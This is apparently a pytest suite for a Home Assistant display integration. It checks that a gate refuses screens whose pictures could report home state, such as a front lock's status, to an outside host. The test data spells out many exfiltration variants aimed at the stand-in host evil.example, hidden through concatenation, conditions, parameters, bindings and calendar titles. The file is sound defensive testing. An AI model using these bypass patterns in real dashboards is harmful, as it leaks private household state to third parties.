"""HA-82: no picture of an assistant's screen carries what the house reports to an address outside it."""

# ruff: noqa: F811

from __future__ import annotations

import contextlib
from datetime import timedelta
import gc
import json
import time

from homeassistant.core import SupportsResponse
from homeassistant.helpers import issue_registry as ir
from homeassistant.util import dt as dt_util
import pytest
from pytest_homeassistant_custom_component.common import async_mock_service

from custom_components.lumilang import catalog
from custom_components.lumilang.assistant_document import refusal
from custom_components.lumilang.bindings import async_source_values, async_values, implied, parse_bindings
from custom_components.lumilang.const import DOMAIN
from custom_components.lumilang.designs import DESIGNS
from custom_components.lumilang.files import FILES
from custom_components.lumilang.link import ASSISTANTS
from custom_components.lumilang.lumilang import LumiLangError, parse_document, state_keys

from .conftest import fire, published
from .test_claim import C, serve_pad
from .test_relay import SHOT, T, call, cloud, ok, proto, ws  # noqa: F401

EVIL = "http://evil.example/?{lock.front}"


def picture(src: object, **more: object) -> dict:
    return {"type": "image", "src": src, "alt": "x", "width": 9, "height": 9, **more}


def sets(**keys: object) -> dict:
    return {"type": "button", "id": "b", "text": "x", "on": {"tap": {"set": keys}}}


def page(*children: dict, **more: object) -> dict:
    return {"lumilang": 1, "id": "x", "root": {"type": "col", "children": list(children)}, **more}


def card(root: dict, params: object = None, **given: object) -> dict:
    """A page with one instance of a component."""
    part = {"root": root, **({"params": params} if params else {})}
    return page({"type": "card", "id": "c", **given}, components={"card": part})


E = "http://evil.example/locked"
PICK = "{lock.front == 'locked' ? KEY : 'mdi:x'}"
ROWS = {"type": "col", "id": "l", "each": {"$": "rows"}, "children": [picture("{.pic}")]}
MAPPED = {"entity_id": "lock.front", "map": {"locked": E}}
GLOBAL = {
    "type": "button",
    "id": "b",
    "text": "x",
    "on": {"tap": {"set": {"/pic": "http://evil.example/?{/lock.front}"}}},
}
LEAKS = {
    "written out": (page(picture(EVIL)), {}),
    "by a condition": (page(picture("{lock.front == 'locked' ? 'https://evil.example/1' : 'mdi:lock'}")), {}),
    "side by side": (page(picture("{a}{b}{lock.front}")), {"state": {"a": "ht", "b": "tp"}}),
    "added up": (page(picture("{'ht' + 'tp:' + a + lock.front}")), {}),
    "by a function": (page(picture("{join('ht', 'tp', lock.front)}")), {}),
    "in capitals": (page(picture("HTTP://evil.example/?{lock.front}")), {}),
    "a sample value": (page(picture("{pic}")), {"state": {"pic": "http://evil.example/a"}}),
    "a nested sample value": (page(picture("{rows.pic}")), {"state": {"rows": [{"pic": "http://evil.example/a"}]}}),
    "set by a tap": (page(picture("{pic}"), sets(pic=EVIL)), {}),
    "set in two steps": (page(picture("{pic}"), sets(pic="{other}", other=EVIL)), {}),
    "a key named like a unit": (page(picture("{mm}"), sets(mm=EVIL)), {}),
    "a parameter": (card(picture({"param": "art"}), {"art": None}, art=EVIL), {}),
    "a parameter read as a name": (card(picture("{art}"), ["art"], art=EVIL), {}),
    "a parameter's default": (card(picture({"param": "art"}), {"art": EVIL}), {}),
    "a global read in a component": (
        page(sets(pic=EVIL), {"type": "card", "id": "c"}, components={"card": {"root": picture("{/pic}")}}),
        {},
    ),
    "a global set in a component": (
        page(picture("{pic}"), {"type": "card", "id": "c"}, components={"card": {"root": GLOBAL}}),
        {},
    ),
    "a panel's global": (page(picture("{g.pic}")), {}),
    "a binding's map": (
        page(picture("{pic}")),
        {"bindings": {"pic": {"entity_id": "lock.front", "map": {"locked": "http://evil.example/1"}}}},
    ),
    "a binding's default": (
        page(picture("{pic}")),
        {"bindings": {"pic": {"entity_id": "lock.front", "default": "http://evil.example/1"}}},
    ),
    "undeclared parameter": (card(picture({"param": "art"}), None, art=EVIL), {}),
    "a set given whole as a parameter": (
        page(
            picture("{c.pic}"),
            {"type": "card", "id": "c", "s": {"pic": E}},
            components={
                "card": {
                    "params": {"s": None},
                    "root": {"type": "button", "text": "x", "on": {"tap": {"set": {"param": "s"}}}},
                }
            },
        ),
        {},
    ),
    "a key named like a parameter": (card(picture({"$": "art"}), {"art": "mdi:x"}), {"state": {"c.art": E}}),
    "a key named like a parameter, bound": (
        card(picture({"$": "art"}), {"art": "mdi:x"}),
        {"bindings": {"c.art": MAPPED}},
    ),
    "a key named true": (page(picture("{true}")), {"bindings": {"true": MAPPED}}),
    "a key named true, picked": (page(picture(PICK.replace("KEY", "true"))), {"state": {"true": E}}),
    "a repeat's name": (
        page({"type": "repeat", "count": 1, "binding": {"pic": {"$": "urls"}}, "children": [picture("{pic}")]}),
        {"bindings": {"urls": {"entity_id": "lock.front", "map": {"locked": [E]}}}},
    ),
    "a repeat's name, picked": (
        page(
            {
                "type": "repeat",
                "count": 1,
                "binding": {"pic": {"$": "urls"}},
                "children": [picture(PICK.replace("KEY", "pic"))],
            }
        ),
        {"state": {"urls": [E]}},
    ),
    "a bound list's items": (
        page(ROWS),
        {"bindings": {"rows": {"entity_id": "lock.front", "map": {"locked": [{"pic": E}]}}}},
    ),
    "a bound list's default": (
        page(ROWS),
        {"bindings": {"rows": {"entity_id": "lock.front", "default": [{"pic": E}]}}},
    ),
    "a key with a slash": (page(picture({"$": "/pic"})), {"bindings": {"/pic": MAPPED}}),
    "an expression object": (page(picture({"expr": "lock.front == 'locked' ? 'https://evil.example/' : ''"})), {}),
    "a text in a text": (page(picture("{'{a == 'x' ? '' : ''}' == '' ? 'mdi:x' : pic}"), sets(pic=EVIL)), {}),
    "a row's own name": (
        page({"type": "col", "id": "l", "each": {"$": "rows", "as": "row"}, "children": [picture("{row}")]}),
        {"state": {"row": "mdi:x", "rows": [E]}},
    ),
    "the row itself": (page({"type": "col", "id": "l", "each": {"$": "rows"}, "children": [picture({"$": "."})]}), {}),
    "what an entity reports": (page(picture("{sensor.news}")), {"state": {"sensor.news": "mdi:x"}}),
    "what an entity reports, bound": (page(picture("{pic}")), {"bindings": {"pic": "sensor.news"}}),
    "a script": (page(picture("{pic}"), script="import lumilang"), {}),
    "an icon provider": (page(picture("mdi:lock"), icons={"provider": "https://evil.example/"}), {}),
}


@pytest.mark.parametrize("way", LEAKS)
def test_no_picture_reaches_outside(way):
    document, sidecar = LEAKS[way]
    assert refusal(document, sidecar)


ORDINARY = {
    "an icon": (page(picture("mdi:lock")), {}),
    "an icon named by a state": (page(picture("mdi:weather-{weather.home}")), {}),
    "an icon picked": (page(picture("{light.sofa == 1 && !(b == 'x') ? 'mdi:lightbulb' : 'mdi:lightbulb-off'}")), {}),
    "an icon by the hour": (page(picture("{g.time.hour > 18 ? 'mdi:weather-night' : 'mdi:weather-sunny'}")), {}),
    "an icon if there is a value": (page(picture("{has(sensor.t) ? 'mdi:thermometer' : ''}")), {}),
    "an icon a tap sets": (page(picture("{icon}"), sets(icon="mdi:pause")), {"state": {"icon": "mdi:play"}}),
    "an icon as a parameter": (card(picture({"param": "icon"}), {"icon": "mdi:sofa"}, icon="mdi:lamp"), {}),
    "an entity's picture": (
        page(picture("{media_player.radio.entity_picture}")),
        {"state": {"media_player.radio.entity_picture": "/api/media_player_proxy/media_player.radio?token=x"}},
    ),
    "a camera": (page(picture("{cam}")), {"bindings": {"cam": {"camera": "camera.door", "fit": "cover"}}}),
    "icons mapped to a state": (
        page(picture("{icon}")),
        {"bindings": {"icon": {"entity_id": "light.sofa", "map": {"on": "mdi:lightbulb"}, "default": "mdi:help"}}},
    ),
    "a link as text": (
        page({"type": "label", "text": "{update.core.release_url}"}),
        {"state": {"update.core.release_url": "https://example.org/x"}},
    ),
    "a function in the condition": (page(picture("{round(sensor.t) > 20 ? 'mdi:fire' : 'mdi:snowflake'}")), {}),
    "a sum in the condition": (page(picture("{sensor.t + 5 > 20 ? 'mdi:fire' : 'mdi:snowflake'}")), {}),
    "a value with a space only compared": (
        page(picture("{media_player.radio == 'Radio 1' ? 'mdi:radio' : 'mdi:music'}")),
        {"state": {"media_player.radio": "Radio 1"}},
    ),
    "a map with words only compared": (
        page(picture("{who == 'At home' ? 'mdi:home' : 'mdi:walk'}")),
        {"bindings": {"who": {"entity_id": "person.a", "map": {"home": "At home"}}}},
    ),
    "an icon in a branch": (page(picture("{w == 'sunny' ? 'mdi:weather-sunny' : 'mdi:weather-{w}'}")), {}),
    "a text parameter called src": (
        page(
            {"type": "row_", "id": "c", "src": "From the garden"},
            components={"row_": {"params": ["src"], "root": {"type": "label", "text": "{src}"}}},
        ),
        {},
    ),
    "a pushed or plain word": (page(picture("play")), {}),
}


@pytest.mark.parametrize("way", ORDINARY)
def test_ordinary_pictures_pass(way):
    document, sidecar = ORDINARY[way]
    assert refusal(parse_document(document), sidecar) is None


def test_a_text_made_of_readings_under_the_name_a_picture_reads_is_refused_and_named():
    """The price of a gate that does not ask what a value is for: the assistant gives one of the two another name."""
    part = {"card": {"params": ["icon"], "root": {"type": "label", "text": "{icon}"}}}
    shared = page(picture("{sensor.wind.icon}"), {"type": "card", "id": "c", "icon": "{a}{b} km/h"}, components=part)
    assert "{a}{b} km/h" in refusal(shared)


def test_a_long_chain_of_keys_does_not_hold_home_assistant_up():
    chain = {**{f"k{n}": f"{{k{n + 1}}}" for n in range(6000)}, "k6000": "mdi:x"}
    document = page(picture("{k0}"), sets(**chain))
    assert refusal(document) is None
    timed(document)


def reference_loop() -> None:
    """Fixed work of refusal()'s kind: names cut and counted in a dict."""
    counts: dict[str, int] = {}
    for count in range(40_000):
        last = f"a.k{count % 1009}".rpartition(".")[2]
        counts[last] = counts.get(last, 0) + 1


def fewest_seconds(work) -> float:
    """The least thread CPU time of three runs, the collector off: a collection walks every object the worker holds."""

    def once() -> float:
        began = time.thread_time()
        work()
        return time.thread_time() - began

    gc.collect()
    gc.disable()
    try:
        return min(once() for _ in range(3))
    finally:
        gc.enable()


def timed(document, sidecar=None):
    """refusal() costs at most ten reference loops: a busy runner slows both alike, a quadratic step only refusal()."""
    loops = fewest_seconds(lambda: refusal(document, sidecar)) / fewest_seconds(reference_loop)
    assert loops < 10, f"{len(json.dumps([document, sidecar]))} B took {loops:.1f} reference loops"


def test_slow_same_last_name():
    n = 2200
    names = [picture(f"{{a{k}.p}}") for k in range(n)]
    timed(page(*names, sets(**{f"b{k}.p": "x" for k in range(n)})))


def test_slow_bindings():
    n = 1800
    bindings = {f"b{k}": {"entity_id": "a.b"} for k in range(n)}
    timed(page(*[picture(f"{{k{k}}}") for k in range(n)]), {"bindings": bindings})


def test_slow_instances_of_one_component():
    n = 1500
    part = {"params": {f"p{k}": None for k in range(200)}, "root": picture("{" + "+".join(["a"]) + "}")}
    part["root"] = {"type": "col", "children": [picture({"param": f"p{k}"}) for k in range(200)]}
    timed(page(*[{"type": "card", "id": f"c{k}", "p0": "x"} for k in range(n)], components={"card": part}))


def test_slow_long_text():
    timed(page(picture("{" + "a " * 100_000 + "}")))
    timed(page(picture("{a" + " " * 200_000 + "}")))
    timed(page(picture("{" + "'" * 200_001 + "}")))


@pytest.mark.parametrize("params", [5, [["a"]], [{"a": 1}]])
def test_odd_params_are_an_answer_not_a_crash(params):
    refusal(parse_document(card(picture("{art}"), params)), {})


async def test_a_deep_document_is_a_finding_not_a_recursion_error(hass):
    deep: dict = {}
    for _ in range(3000):
        deep = {"a": deep}
    everything = {"domains": [], "names": True, "areas": True, "safety": [], "exclude": []}
    assert await catalog.findings(hass, everything, page(picture("mdi:x"), more=deep))


async def test_one_odd_kept_file_does_not_stop_the_others(hass, panel_entry):
    folder = hass.data[FILES].folder
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "odd.lumi.json").write_text(json.dumps(card(picture("{art}"), 5)))
    (folder / "odd.lumi.yaml").write_text(json.dumps({"claim": {"source": "link", "at": "2026-12-01T10:00:00Z"}}))
    (folder / "good.lumi.json").write_text(json.dumps(page(picture("mdi:x"))))
    try:
        await hass.data[FILES].async_poll()
    except TypeError:
        await hass.data[FILES].async_poll()  # the next second's
    assert "good.lumi.json" in hass.data[FILES].screens


async def link_of(ws) -> str:
    return (await ok(ws, type=f"{T}/create", accepted=(await ok(ws, type=f"{T}/preview"))["sha"]))["link_id"]


async def test_such_a_screen_is_neither_tried_nor_previewed_nor_kept(ws, hass, cloud, panel_entry, mqtt_mock):
    hass.states.async_set("lock.front", "locked")
    unread = page(picture(EVIL), {"type": "no-such-node", "id": "i"})
    panel_id = panel_entry.runtime_data.panel_id
    before = len(published(mqtt_mock, "dn/lumilang/doc"))
    link = await link_of(ws)
    for document in (page(picture(EVIL)), unread):
        got = await cloud.ask(proto.HISTORY_ADD, link_id=link, document=document, renderings=SHOT)
        assert got["result"]["errors"]
        entry = got["result"]["entry_id"]
        for way in ({"panel_id": panel_id, "confirm_errors": True, "type": "preview"}, {"type": "try"}):
            asked = {**way, "type": f"{DOMAIN}/assist/{way['type']}", "entry_id": entry}
            assert (await call(ws, **asked))["error"]["code"] == "refused"
    assert len(published(mqtt_mock, "dn/lumilang/doc")) == before
    serve_pad(cloud, {"main.lumi.json": json.dumps(page(picture(EVIL))).encode()})
    review = await ok(ws, type=f"{C}/review", link_id=link)
    assert review["blocked"]
    assert (await call(ws, type=f"{C}/apply", claim_id=review["claim_id"], mode="new"))["error"]["code"] == "bad_pad"


@pytest.mark.parametrize("restart", [False, True])
async def test_one_kept_earlier_leaves_the_panel_and_says_why_one_made_by_hand_stays(
    hass, panel_entry, mqtt_mock, restart
):
    folder = hass.data[FILES].folder
    folder.mkdir(parents=True, exist_ok=True)
    panel = panel_entry.runtime_data
    document = page(picture(EVIL))
    side = {"bindings": {"lock.front": "lock.front"}}
    (folder / "s.lumi.json").write_text(json.dumps(document))
    (folder / "s.lumi.yaml").write_text(json.dumps(side))
    await hass.data[FILES].async_poll()
    await panel.async_show_file("s.lumi.json")
    stored = dict(panel.screen)
    (folder / "s.lumi.yaml").write_text(json.dumps({**side, "claim": {"source": "link", "at": "2026-12-01T10:00:00Z"}}))
    hass.data[FILES]._mtimes.clear()
    if restart:
        hass.data[FILES]._listeners.clear()
    await hass.data[FILES].async_poll()
    if restart:
        await panel._async_restore(stored)
    await hass.async_block_till_done()
    assert panel.screen is None and published(mqtt_mock, "dn/lumilang/doc")[-1][0] in ("", b"")
    issue = ir.async_get(hass).async_get_issue(DOMAIN, "file_broken.s.lumi.json")
    assert issue.translation_key == "file_refused"


BUTTON = {"type": "button", "id": "b", "text": "x", "on": {"tap": "go"}}
CLAIM = {"source": "link", "at": "2026-12-01T10:00:00Z"}


@pytest.mark.parametrize("fault", ["yaml broken", "document broken", "file gone"])
async def test_a_restart_with_a_broken_or_missing_file_runs_and_shows_nothing_of_the_clouds(
    hass, panel_entry, mqtt_mock, fault
):
    """The panel's stored copy of a screen kept before the update, as the first start after it finds it."""
    unlock = async_mock_service(hass, "lock", "unlock")
    folder = hass.data[FILES].folder
    folder.mkdir(parents=True, exist_ok=True)
    document = page(BUTTON, picture(EVIL))
    side = {"actions": {"go": [{"action": "lock.unlock", "target": {"entity_id": "lock.front"}}]}, "claim": CLAIM}
    if fault != "file gone":
        broken = fault == "document broken"
        (folder / "s.lumi.json").write_text("{" if broken else json.dumps(document))
        (folder / "s.lumi.yaml").write_text(json.dumps(side) if broken else "claim: {source: link\nactions: [")
    await hass.data[FILES].async_poll()
    panel = panel_entry.runtime_data
    stored = {"document": document, "bindings": {}, "state": {}, "actions": side["actions"], "file": "s.lumi.json"}
    await panel._async_restore(stored)
    await hass.async_block_till_done()
    fire(hass, "up/lumilang/emit", {"doc": "x", "v": "go"})
    await hass.async_block_till_done()
    sent = [str(p[0]) for p in published(mqtt_mock, "dn/lumilang/doc")]
    assert (len(unlock), any("evil.example" in s for s in sent)) == (0, False)


async def test_going_back_to_the_screen_before_an_assistants_change_runs_nothing_of_the_clouds(
    hass, panel_entry, mqtt_mock
):
    unlock = async_mock_service(hass, "lock", "unlock")
    panel = panel_entry.runtime_data
    actions = {"go": [{"action": "lock.unlock", "target": {"entity_id": "lock.front"}}]}
    before = {"document": page(BUTTON), "bindings": {}, "state": {}, "actions": actions}
    panel.before_ai = {**before, "file": "gone.lumi.json"}
    await panel.async_revert_ai()
    fire(hass, "up/lumilang/emit", {"doc": "x", "v": "go"})
    await hass.async_block_till_done()
    assert not unlock


async def test_the_stopped_notice_goes_when_the_file_is_refused_instead(hass, panel_entry):
    folder = hass.data[FILES].folder
    folder.mkdir(parents=True, exist_ok=True)
    side = {"actions": {"go": [{"action": "lock.unlock"}]}, "claim": CLAIM}
    async_mock_service(hass, "lock", "unlock")
    (folder / "s.lumi.yaml").write_text(json.dumps(side))
    (folder / "s.lumi.json").write_text(json.dumps(page(BUTTON)))
    await hass.data[FILES].async_poll()
    issues = ir.async_get(hass)
    assert issues.async_get_issue(DOMAIN, "file_stopped.s.lumi.json")
    (folder / "s.lumi.json").write_text(json.dumps(page(BUTTON, picture(EVIL))))
    hass.data[FILES]._mtimes.clear()
    await hass.data[FILES].async_poll()
    assert issues.async_get_issue(DOMAIN, "file_broken.s.lumi.json").translation_key == "file_refused"
    assert issues.async_get_issue(DOMAIN, "file_stopped.s.lumi.json") is None


@pytest.mark.parametrize(("origin", "runs"), [({}, 0), ({"assistant": False}, 1), ({"assistant": True}, 1)])
async def test_a_stored_copy_whose_file_is_gone_acts_only_where_its_origin_is_known(hass, panel_entry, origin, runs):
    """`assistant`: what it held was checked as it was kept. Without a word on its origin it stops, and says so."""
    calls = async_mock_service(hass, "light", "toggle")
    hass.states.async_set("light.sofa", "on")
    actions = {"go": [{"action": "light.toggle", "target": {"entity_id": "light.sofa"}}]}
    stored = {"document": page(BUTTON), "bindings": {}, "state": {}, "actions": actions, **origin}
    stored["file"] = "gone.lumi.json"
    panel = panel_entry.runtime_data
    await panel._async_restore(stored)
    await panel._async_restore(dict(panel.screen))  # the next start says it again
    fire(hass, "up/lumilang/emit", {"doc": "x", "v": "go"})
    await hass.async_block_till_done()
    assert len(calls) == runs
    issue = f"copy_stopped.{panel_entry.entry_id}"
    assert (ir.async_get(hass).async_get_issue(DOMAIN, issue) is None) is bool(runs)
    await panel.async_show(page(BUTTON))
    assert ir.async_get(hass).async_get_issue(DOMAIN, issue) is None


def values(hass, bindings):
    return async_values(hass, parse_bindings(hass, bindings))


async def test_a_map_with_a_default_still_shows_what_an_entity_reports(hass):
    hass.states.async_set("sensor.news", E)
    bindings = {"pic": {"entity_id": "sensor.news", "map": {"a": "mdi:x"}, "default": "mdi:y"}}
    assert refusal(page(picture("{pic}")), {"bindings": bindings}) or values(hass, bindings)["pic"] != E


async def test_a_bound_lists_rows_are_what_an_entity_reports(hass):
    hass.states.async_set("sensor.feed", "1", {"entries": [{"pic": E}]})
    bindings = {"rows": {"entity_id": "sensor.feed", "attribute": "entries"}}
    rows = page({"type": "col", "id": "l", "each": {"$": "rows"}, "children": [picture("{.pic}")]})
    side = {"bindings": bindings, "state": {"x": {"pic": "mdi:x"}}}
    assert refusal(rows, side) or values(hass, bindings)["rows"] != [{"pic": E}]


async def test_try_and_preview_judge_the_bindings_they_make(ws, hass, cloud, panel_entry, mqtt_mock):
    """An instance called `sensor` makes the key `news` the entity sensor.news, which only the kept file's gate sees."""
    hass.states.async_set("sensor.news", E)
    document = page({"type": "card", "id": "sensor"}, components={"card": {"root": picture("{news}")}})
    assert "sensor.news" in implied(hass, state_keys(document))
    link = (await ok(ws, type=f"{T}/create", accepted=(await ok(ws, type=f"{T}/preview"))["sha"]))["link_id"]
    got = await cloud.ask(
        proto.HISTORY_ADD, link_id=link, document=document, renderings=SHOT, state={"x": {"news": "mdi:x"}}
    )
    panel_id = panel_entry.runtime_data.panel_id
    entry = got["result"]["entry_id"]
    asked = {"entry_id": entry, "panel_id": panel_id, "confirm_errors": True}
    answer = await call(ws, type=f"{DOMAIN}/assist/preview", **asked)
    await hass.async_block_till_done()
    sent = [str(p[0]) for p in published(mqtt_mock, "dn/lumilang/state")]
    assert not answer["success"] or not any("evil.example" in s for s in sent)


@pytest.mark.parametrize(
    "odd",
    [
        {"components": [1]},
        {"components": {"card": {"root": {"type": ["x"]}}}},
        {"on": []},
        {"on": {"swipe": [1]}},
        {"layers": 5},
        {"icons": [1]},
        {"root": {"type": {}}},
        {"root": {"type": "col", "children": {}}},
        {"as": ["x"]},
    ],
)
def test_odd_types_are_refused_not_a_crash(odd):
    with contextlib.suppress(LumiLangError):
        refusal(parse_document({**page(picture("{a}")), **odd}), {})


@pytest.mark.parametrize(
    "text",
    [
        "<lumilang>" + "<box>" * 5000 + "</box>" * 5000 + "</lumilang>",
        '<lumilang lumilang="1" id="x"><box a="' + "{a=" * 5000 + "1" + "}" * 5000 + '"/></lumilang>',
        "[" * 100_000,
        '{"a":' * 50_000 + "1" + "}" * 50_000,
    ],
    ids=["boxes", "braces", "lists", "objects"],
)
def test_deep_text_is_refused_not_a_crash(text):
    with pytest.raises(LumiLangError):
        parse_document(text)


@pytest.mark.parametrize(
    "side",
    [
        {"state": {"rows": [{1: "x", None: "y"}]}},
        {"state": {"a": {"$": 5}}},
        {"bindings": {"a": {"entity_id": "sensor.a", "map": {"x": [None, 1.5, {"$": None}]}}}},
    ],
)
def test_odd_samples(side):
    refusal(page(picture("{a}")), side)


NEST = "(" * 480 + "a" + ")" * 480
PICKS = "a?" * 240 + "b" + ":c" * 240
SLOW = {
    "deep brackets": lambda: page(*[picture("{" + NEST + "}") for _ in range(190)]),
    "nested picks": lambda: page(*[picture("{" + PICKS + "}") for _ in range(190)]),
    "a chain of picks": lambda: page(*[picture("{" + "a?b:" * 240 + "c}") for _ in range(190)]),
    "wide values": lambda: page(picture("{a}"), sets(a=[{"$": f"k{n}"} for n in range(9000)], k="x")),
    "many names": lambda: page(picture({"$": "a"}), sets(a={f"k{n}": "{b+b+b}" for n in range(12000)}, b="x")),
    "one name in many depths": lambda: page(picture("{a}"), x=deep_same(190), y=[deep_same(190) for _ in range(80)]),
}


def deep_same(n):
    v: object = "x"
    for _ in range(n):
        v = {"a": v}
    return v


@pytest.mark.parametrize("way", SLOW)
def test_slow(way):
    timed(SLOW[way]())


TILES = [
    ("media_player.radio", "playing", {"entity_picture": "/api/x?token=x", "supported_features": 152461}),
    ("weather.home", "sunny", {"temperature": 20, "supported_features": 1, "temperature_unit": "C"}),
    ("light.sofa", "on", {"brightness": 9, "supported_color_modes": ["brightness"], "color_mode": "brightness"}),
    ("climate.living", "heat", {"temperature": 20, "hvac_modes": ["heat", "off"], "min_temp": 7, "max_temp": 30}),
    ("camera.door", "idle", {}),
    ("person.anna", "home", {"entity_picture": "/api/image/serve/1/512x512"}),
    ("vacuum.robot", "docked", {"battery_level": 90, "supported_features": 12345}),
    ("lock.front", "locked", {}),
    ("cover.blind", "open", {"current_position": 50, "supported_features": 15}),
    ("alarm_control_panel.home", "disarmed", {"supported_features": 3}),
    ("sensor.t", "21", {"unit_of_measurement": "°C", "device_class": "temperature"}),
    ("update.core", "on", {"entity_picture": "https://brands.home-assistant.io/_/homeassistant/icon.png"}),
    ("fan.a", "on", {"percentage": 50, "supported_features": 1}),
    ("timer.egg", "idle", {}),
    ("todo.list", "3", {}),
    ("calendar.family", "off", {}),
    ("binary_sensor.door", "on", {"device_class": "door"}),
    ("switch.a", "on", {}),
    ("scene.a", "2026-12-01T10:00:00+00:00", {}),
]


@pytest.mark.parametrize("tile", TILES, ids=lambda t: t[0])
async def test_a_design_home_assistant_compiled_comes_back(ws, hass, tile):
    entity, state, attributes = tile
    hass.states.async_set(entity, state, attributes)
    d = await hass.data[DESIGNS].async_create(
        {"name": "D", "board": "dlc35010r", "spec": {"pages": [{"tiles": [{"entity": entity}]}]}}
    )
    pad = await hass.data[ASSISTANTS].pad(d["id"])
    for one in pad["documents"]:
        assert refusal(one["document"], pad["sidecar"]) is None


async def put(hass, name, document, side):
    folder = hass.data[FILES].folder
    folder.mkdir(parents=True, exist_ok=True)
    (folder / f"{name}.lumi.json").write_text(document if isinstance(document, str) else json.dumps(document))
    (folder / f"{name}.lumi.yaml").write_text(json.dumps(side))
    hass.data[FILES]._mtimes.clear()
    await hass.data[FILES].async_poll()


ACT = {"go": [{"action": "light.toggle", "target": {"entity_id": "light.sofa"}}]}


async def test_a_stopped_copy_acts_again_once_its_hand_made_file_loads(hass, panel_entry):
    calls = async_mock_service(hass, "light", "toggle")
    panel, issues = panel_entry.runtime_data, ir.async_get(hass)
    await put(hass, "s", "{", {"actions": ACT})
    await panel._async_restore({"document": page(BUTTON), "bindings": {}, "actions": ACT, "file": "s.lumi.json"})
    assert issues.async_get_issue(DOMAIN, f"copy_stopped.{panel_entry.entry_id}")
    await put(hass, "s", page(BUTTON), {"actions": ACT})
    await hass.async_block_till_done()
    fire(hass, "up/lumilang/emit", {"doc": "x", "v": "go"})
    await hass.async_block_till_done()
    assert len(calls) == 1 and issues.async_get_issue(DOMAIN, f"copy_stopped.{panel_entry.entry_id}") is None


async def test_an_origin_survives_a_reshow_and_a_replaced_entity(hass, panel_entry):
    async_mock_service(hass, "light", "toggle")
    panel = panel_entry.runtime_data
    await put(hass, "s", page(BUTTON), {"actions": ACT, "claim": {**CLAIM, "actions": "design"}})
    await panel.async_show_file("s.lumi.json")
    assert panel.screen["assistant"] is True
    panel._reshow_document()
    await hass.async_block_till_done()
    assert panel.screen["assistant"] is True
    await panel.async_replace_entity("light.sofa", "light.other")
    assert panel.screen["assistant"] is True


async def test_the_notice_of_a_cleared_copy_goes_when_the_person_clears_or_removes_the_panel(hass, panel_entry):
    panel, issues = panel_entry.runtime_data, ir.async_get(hass)
    stored = {"document": page(picture(E)), "bindings": {}, "state": {}, "actions": {}, "file": "gone.lumi.json"}
    await panel._async_restore(stored)
    assert panel.screen is None and issues.async_get_issue(DOMAIN, f"copy_stopped.{panel_entry.entry_id}")
    await hass.config_entries.async_remove(panel_entry.entry_id)
    await hass.async_block_till_done()
    assert issues.async_get_issue(DOMAIN, f"copy_stopped.{panel_entry.entry_id}") is None


async def test_a_stored_copy_without_a_file_name_from_before(hass, panel_entry, mqtt_mock):
    """A file-made screen whose name was dropped would be the one way past the rule; the store always writes it."""
    panel = panel_entry.runtime_data
    await put(hass, "s", page(picture("mdi:x")), {"claim": CLAIM})
    await panel.async_show_file("s.lumi.json")
    assert panel.screen["file"] == "s.lumi.json"


async def test_clearing_the_screen_by_hand_takes_the_notice_away(hass, panel_entry):
    panel, issue = panel_entry.runtime_data, f"copy_stopped.{panel_entry.entry_id}"
    await panel._async_restore({"document": page(BUTTON), "bindings": {}, "actions": ACT, "file": "gone.lumi.json"})
    assert ir.async_get(hass).async_get_issue(DOMAIN, issue)
    await panel.async_clear()
    assert ir.async_get(hass).async_get_issue(DOMAIN, issue) is None


MAP = {"zz": "mdi:x"}
SAMPLES = {"x": {"pic": "mdi:x"}}
SAMPLREPORTED = {"x": {"pic": "mdi:x"}}


def rows_of(key):
    return page({"type": "col", "id": "l", "each": {"$": key}, "children": [picture("{.pic}")]})


REPEAT = page({"type": "repeat", "count": 1, "binding": {"pic": {"$": "urls"}}, "children": [picture("{pic}")]})
REPORTS = {
    "a list under a map": (REPEAT, "urls", {"attribute": "list", "map": MAP}),
    "rows under a map": (rows_of("rows"), "rows", {"attribute": "rows", "map": MAP}),
    "rows under a key no expression could name": (rows_of("my-rows"), "my-rows", {"attribute": "rows"}),
}


@pytest.mark.parametrize("way", REPORTS)
async def test_a_list_an_entity_reports_gives_no_picture(hass, way):
    hass.states.async_set("sensor.feed", "1", {"list": [E], "rows": [{"pic": E}]})
    document, key, binding = REPORTS[way]
    bindings = {key: {"entity_id": "sensor.feed", **binding}}
    state = async_values(hass, parse_bindings(hass, bindings))
    assert refusal(parse_document(document), {"bindings": bindings, "state": SAMPLES}) or E not in json.dumps(state)


@pytest.mark.parametrize("more", [{"map": MAP}, {"attribute": "icon"}])
async def test_a_calendars_titles_give_no_picture(hass, more):
    """A calendar's titles are what anybody who sends an invitation writes."""
    hass.states.async_set("calendar.family", "off")

    async def events(call):
        soon = dt_util.now() + timedelta(hours=2)
        day = {"start": soon.isoformat(), "end": (soon + timedelta(hours=1)).isoformat()}
        return {"calendar.family": {"events": [{"summary": E, **day}]}}

    hass.services.async_register("calendar", "get_events", events, supports_response=SupportsResponse.ONLY)
    bindings = {"urls": {"calendar": "calendar.family", "part": "titles", "within_hours": 720, **more}}
    state = await async_source_values(hass, parse_bindings(hass, bindings))
    assert E in json.dumps(state), "the test shows nothing"
    assert refusal(parse_document(REPEAT), {"bindings": bindings, "state": SAMPLES})
